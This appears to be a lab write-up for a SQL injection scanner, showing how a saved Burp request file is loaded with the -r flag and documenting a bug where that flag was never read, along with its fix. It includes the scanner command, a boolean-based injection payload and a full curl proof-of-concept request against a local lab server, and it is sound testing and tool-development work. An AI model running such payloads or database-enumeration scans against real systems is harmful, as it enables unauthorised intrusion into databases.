# LAB-17 — Loading a saved Burp request (`-r`)

**Target** `labs/burp-request.txt`
**Transcript** [`../transcripts/LAB-17-burp-request-file.txt`](../transcripts/LAB-17-burp-request-file.txt)

Real targets rarely reduce to a URL on a command line: the request that reaches
the vulnerable code carries a session cookie, a CSRF token, a content type and
whatever headers the application insists on. The usual workflow is to copy the
request out of Burp or ZAP and hand the file to the scanner.

```http
POST /mysql/search HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0 Safari/537.36
Accept: text/html,application/xhtml+xml
Content-Type: application/x-www-form-urlencoded
Connection: close

q=Mouse
```

## The run

```sh
sqlex -r lab-writeup/labs/burp-request.txt -t B -b --flush-session \
      --threads 8 --random-agent --current-db --dbs
```

## Result

```
[SUCCESS] 'q' is vulnerable
  Payload  : ' AND 06163=6163-- wXyW

[POC] curl -sS -k -i -X POST \
      -H 'Accept: text/html,application/xhtml+xml' -H 'Connection: close' \
      -H 'Content-Type: application/x-www-form-urlencoded' \
      -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64) ...' \
      --data-raw 'q=Mouse%27%20AND%2006163%3D6163--%20wXyW' \
      'http://127.0.0.1:8000/mysql/search'

[INFO] current database: 'shop'
```

The target URL is reconstructed from the request line and the `Host` header, the
body becomes the POST data, and the remaining headers are carried on every
request — visible in the PoC, which reproduces the original request plus the
payload.

## Defect this lab exposed

`-r` was declared as a flag, documented in the README with a usage example, and
**read by nothing**. With no `--url`, the target stayed empty and the scan died
immediately:

```
[ERROR] User-Agent: Get "": unsupported protocol scheme ""
[STATS] 6 requests in 0.3s
```

Implemented in `cmd/sqlex/requestfile.go` ([FIXES.md #16](../FIXES.md)):
CRLF and LF request files, absolute-form and origin-form request lines, `Host` →
authority (with `--force-ssl` and `:443` honoured for the scheme), `Cookie`
routed to the cookie parameter type rather than left as a generic header, and
`Content-Length` dropped so it is recomputed per request.
